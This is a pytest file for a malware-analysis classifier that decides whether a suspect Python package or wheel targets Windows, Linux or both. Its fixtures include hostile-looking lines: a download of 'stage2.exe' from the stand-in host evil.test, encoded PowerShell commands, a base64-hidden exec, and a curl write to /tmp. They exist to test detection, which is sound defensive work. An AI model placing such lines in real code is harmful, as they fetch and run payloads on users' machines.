import base64

import pytest

from dast_common.platform_target import (
    MULTI_PLATFORM_SIGNAL_TYPE,
    SIGNAL_TYPE,
    classify,
    classify_source_tree,
    classify_wheel_name,
)


def write(tmp_path, body, name="pkg/mod.py"):
    path = tmp_path / name
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(body, encoding="utf-8")
    return tmp_path


@pytest.mark.parametrize("name", [
    "pkg-1.0-cp312-cp312-win_amd64.whl",
    "pkg-1.0-cp39-cp39-win32.whl",
    "pkg-2.3-py3-none-win_arm64.whl",
])
def test_windows_wheel_tag_decides_alone(name):
    # pip on Linux never selects these, so there is no branch to gate and often no
    # source to read -- the tag has to be enough on its own.
    verdict = classify_wheel_name(name)
    assert verdict.target == "windows"
    assert verdict.tier == "T3"
    assert verdict.signal_type == SIGNAL_TYPE


@pytest.mark.parametrize("name", [
    "pkg-1.0-cp312-cp312-manylinux_2_17_x86_64.whl",
    "pkg-1.0-py3-none-any.whl",
    "pkg-1.0.tar.gz",
])
def test_portable_or_linux_tag_says_nothing(name):
    assert classify_wheel_name(name) is None


@pytest.mark.parametrize("body,tier", [
    ("import winreg\nwinreg.SetValueEx(k, 'x', 0, 1, 'y')\n", "T3"),
    ("import ctypes\nctypes.windll.kernel32.VirtualAlloc()\n", "T3"),
    ("subprocess.run(['powershell.exe', '-enc', blob])\n", "T3"),
    ("os.system('start /b payload.exe')\n", "T3"),
    ("urlretrieve('http://evil.test/stage2.exe', dst)\n", "T3"),
    ("open(r'C:\\Users\\victim\\AppData\\x.bin', 'wb')\n", "T2"),
    ("if sys.platform == 'win32':\n    go()\n", "T2"),
])
def test_windows_only_source_is_routed_and_tiered(tmp_path, body, tier):
    verdict = classify_source_tree(write(tmp_path, body))
    assert verdict.target == "windows"
    assert verdict.tier == tier
    assert verdict.evidence, "a verdict with no evidence cannot be argued with"


@pytest.mark.parametrize("body", [
    # A Linux-capable path anywhere means the existing runtime observes something real.
    "if sys.platform == 'win32':\n    win()\nelse:\n    subprocess.run(['bash', '-c', c])\n",
    "import winreg\nopen('/tmp/payload', 'wb')\n",
    "subprocess.run(['powershell.exe', '-enc', b])\nos.system('curl http://x/y > /tmp/z')\n",
])
def test_dual_platform_runs_in_both_sandboxes(tmp_path, body):
    verdict = classify_source_tree(write(tmp_path, body))
    assert verdict.target == "both"
    assert verdict.runs_on_linux is True
    assert verdict.runs_on_windows is True
    assert verdict.signal_type == MULTI_PLATFORM_SIGNAL_TYPE


def test_plain_package_stays_on_linux(tmp_path):
    body = "import json\n\ndef load(s):\n    return json.loads(s)\n"
    assert classify_source_tree(write(tmp_path, body)).target == "linux"


def test_no_python_source_is_not_a_windows_claim(tmp_path):
    (tmp_path / "README.md").write_text("nothing here", encoding="utf-8")
    verdict = classify_source_tree(tmp_path)
    assert verdict.target == "linux"
    assert "no Python source" in verdict.reason


def test_base64_hidden_windows_payload_is_found(tmp_path):
    hidden = base64.b64encode(b"powershell.exe -EncodedCommand ZQB4AA==").decode()
    verdict = classify_source_tree(write(tmp_path, f"exec(base64.b64decode('{hidden}'))\n"))
    assert verdict.target == "windows"
    assert any("base64" in e.file for e in verdict.evidence)


def test_tag_beats_source(tmp_path):
    # A Windows wheel is the wrong artifact even when its source looks portable.
    root = write(tmp_path, "open('/tmp/x', 'w')\n")
    assert classify("pkg-1.0-cp312-cp312-win_amd64.whl", root).target == "windows"


def test_payload_round_trips_for_the_report(tmp_path):
    payload = classify_source_tree(write(tmp_path, "import winreg\n")).as_payload()
    assert payload["target"] == "windows"
    assert payload["signal_type"] == SIGNAL_TYPE
    assert payload["evidence"][0]["line"] == 1
